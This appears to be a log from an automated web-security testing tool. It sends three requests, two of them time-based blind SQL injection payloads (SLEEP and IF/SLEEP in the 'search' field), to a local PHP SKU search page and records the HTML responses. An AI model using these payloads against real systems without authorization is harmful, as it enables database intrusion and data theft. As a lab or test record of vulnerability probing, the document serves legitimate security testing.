# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-2
- **Identifier**: sqli_time_blind_test
- **Call ID**: 3JWawIUOlIw5sQcTxYSZGi1PvUm

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 2048
method: GET
packet: |-
    POST /sku_search.php HTTP/1.1
    Host: 127.0.0.1:8081
    User-Agent: Mozilla/5.0
    Content-Type: application/x-www-form-urlencoded
    Accept: */*

    search={{PATH}}
paths: |-
    abc%27%20AND%20SLEEP%283%29--%20-
    abc%27%20AND%20IF%281%3D1%2CSLEEP%283%29%2C0%29--%20-
    injecttest
redirect-times: 0
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 3
[info] Concurrency: 3, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [3/3] injecttest -> Status: 200, Size: 1495 bytes
[info] [2/3] abc%27%20AND%20IF%281%3D1%2CSLEEP%283%29%2C0%29--%20- -> Status: 200, Size: 340 bytes
[info] [1/3] abc%27%20AND%20SLEEP%283%29--%20- -> Status: 200, Size: 340 bytes
[info] === Batch Request Summary ===
[info] Total: 3, Success: 3, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2243617755.txt
[info] === Batch HTTP Request Results ===
Total Requests: 3
Successful: 3
Filtered: 0
Errors: 0

--- Request #3 ---
Path: injecttest
Status: 200
Size: 1495 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 00:58:34 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1495

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
            <h2>Search Results</h2>
        <table border="1">
            <thead>
                <tr>
                    <th>ID</th>
                    <th>SKU</th>
                    <th>Name</th>
                    <th>Description</th>
                    <th>Details</th>
                    <th>Actions</th>
                </tr>
            </thead>
            <tbody>
                                    <tr>
                        <td>1</td>
                        <td>TESTINJECT1</td>
                        <td>injecttest</td>
                        <td>probe</td>
                        <td><a href="sku_product_detail.php?id=1">Details</a></td>
                        <td>
                            <form method="post" action="sku_delete.php" style="display:inline;">
                                <input type="hidden" name="id" value="1">
                                <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                            </form>
                        </td>
                    </tr>
                            </tbody>
        </table>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #2 ---
Path: abc%27%20AND%20IF%281%3D1%2CSLEEP%283%29%2C0%29--%20-
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 00:58:34 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #1 ---
Path: abc%27%20AND%20SLEEP%283%29--%20-
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 00:58:34 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      injecttest                                         200      1495      
[info] 2      abc%27%20AND%20IF%281%3D1%2CSLEEP%283%29%2C0%...   200      340       
[info] 1      abc%27%20AND%20SLEEP%283%29--%20-                  200      340       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
